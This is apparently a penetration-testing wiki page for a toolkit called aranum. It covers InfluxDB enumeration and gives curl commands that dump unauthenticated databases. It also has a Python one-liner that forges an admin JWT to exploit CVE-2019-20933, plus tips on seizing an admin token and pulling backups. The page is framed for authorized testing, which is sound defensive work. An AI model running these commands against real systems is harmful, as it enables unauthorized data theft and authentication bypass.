---
service: influxdb
title: InfluxDB
ports: 8086, 8088
aliases: influxdb-http
---

# InfluxDB — quick wins

**When you see it:** 8086/tcp open and `/query?q=SHOW+DATABASES` returns databases without
auth → InfluxDB 1.x with `auth-enabled = false` (the default). Full read of all time-series
data, and 1.x has an authentication-bypass CVE that works even when auth *is* enabled.

> Authorized testing only. Triage is read-only (SHOW/SELECT). Steps marked ✏️ exercise an
> auth-bypass — get sign-off before using CVE-2019-20933.

## Triage (read-only)
```sh
curl -s -D - "http://H:8086/ping" -o /dev/null        # X-Influxdb-Version header
curl -s "http://H:8086/query?q=SHOW+DATABASES&pretty=true"   # unauth = open
curl -s "http://H:8086/debug/vars"                    # Go runtime stats, build info
curl -s "http://H:8086/api/v2/setup"                  # 2.x? (onboarding/token model)
```

## Quick wins

### Dump databases and measurements (unauth 1.x)
```sh
curl -s "http://H:8086/query?q=SHOW+DATABASES&pretty=true"
curl -s "http://H:8086/query?db=DBNAME&q=SHOW+MEASUREMENTS"
curl -s "http://H:8086/query?db=DBNAME&q=SELECT+*+FROM+MEASUREMENT+LIMIT+50"
```
*Why:* with `auth-enabled false`, every database and series is readable — telemetry often
includes hostnames, internal IPs, request logs, and occasionally credentials logged as tags.

### JWT auth bypass — CVE-2019-20933 ✏️
```sh
# InfluxDB 1.x with an empty/blank shared secret: forge a JWT for any user
python3 -c "import jwt,time;print(jwt.encode({'username':'admin','exp':int(time.time())+3600},'',algorithm='HS256'))"
curl -s -H "Authorization: Bearer <JWT>" "http://H:8086/query?q=SHOW+DATABASES"
```
*Why:* if JWT auth is enabled with a blank/guessable shared secret, you sign a token for any
username and bypass authentication entirely — the standard InfluxDB 1.x pre-auth CVE.

### Debug vars → build + config leak
```sh
curl -s "http://H:8086/debug/vars" | python3 -m json.tool | grep -Ei "version|commit|build|cmdline"
```
*Why:* `/debug/vars` is unauthenticated and leaks the exact build/version (for CVE mapping)
plus the process command line — sometimes revealing config paths and flags.

## aranum helpers
- `aranumtoolkit/network/enum-influxdb.sh` — dispatcher (`/ping` version header, unauth `SHOW DATABASES`, `/debug/vars`).

## Gotchas
- InfluxDB 2.x (also 8086) uses token/org auth by default — `SHOW DATABASES` won't work; check `/api/v2/setup` (a `true` "allowed" means it's un-onboarded and you can seize the initial admin token).
- 8088 is the RPC/backup port — `influxd backup` against it can pull the full data set if reachable.
- `auth-enabled = true` blocks the SHOW queries but NOT necessarily the JWT bypass — test CVE-2019-20933 regardless.
- Flux vs InfluxQL: 2.x uses Flux over `/api/v2/query`; the `/query` endpoint is the 1.x path.

## Sources
- CVE-2019-20933 advisories; HackTricks `8086-pentesting-influxdb`; InfluxDB 1.x/2.x API docs.

<!-- rev10:capabilities:start -->
<!-- synced from enum-influxdb.sh @ aranum v0.36.18 on 12DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.18)

### CLI flags

- `--port`
- `--targets`
- `--write`

### External tools used

`curl`

### CVEs / KB references

- [CVE-2019-20933](https://nvd.nist.gov/vuln/detail/CVE-2019-20933)

<!-- rev10:capabilities:end -->

<!-- aranum:dispatcher-findings:start -->
## Dispatcher findings (emitted by `enum-influxdb.sh`)

This list is auto-generated from the dispatcher source
(`aranumtoolkit/network/enum-influxdb.sh`) — every `hit`
and `miss` category the dispatcher can write to `_findings.txt`.

### Finding categories (`hit` calls)

- InfluxDB reachable: — …
- InfluxDB UNAUTH query API

### Documented non-findings (`miss` calls)

- curl not installed — influxdb dispatcher cannot probe

<!-- aranum:dispatcher-findings:end -->
